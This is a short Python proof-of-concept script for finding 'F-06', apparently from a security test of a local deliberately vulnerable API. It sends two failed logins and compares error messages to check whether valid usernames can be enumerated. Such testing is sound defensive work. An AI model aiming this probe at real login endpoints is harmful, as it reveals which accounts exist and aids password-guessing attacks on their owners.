"""Manual proof of concept for F-06: user enumeration via login error messages.

Sends two failed logins, one for an existing user with a wrong password and
one for a username that does not exist, and compares the responses.

Usage:
    python poc/user_enum_manual.py
"""

import os

import requests

BASE_URL = os.environ.get("VAMPI_URL", "http://localhost:5000").rstrip("/")
TIMEOUT = 10


def try_login(username: str, password: str) -> requests.Response:
    return requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": username, "password": password},
        timeout=TIMEOUT,
    )


def main() -> None:
    # 1. Existing user, wrong password
    existing = try_login("name1", "wrongpassword")
    print("Existing user, wrong password:", existing.status_code, existing.text)

    # 2. Username that does not exist
    unknown = try_login("doesnotexist123", "wrongpassword")
    print("Unknown user:                 ", unknown.status_code, unknown.text)

    # 3. Different answers reveal which usernames exist
    if existing.text != unknown.text:
        print("\nResponses differ: valid usernames can be enumerated.")
    else:
        print("\nResponses are identical: no enumeration through this endpoint.")


if __name__ == "__main__":
    main()
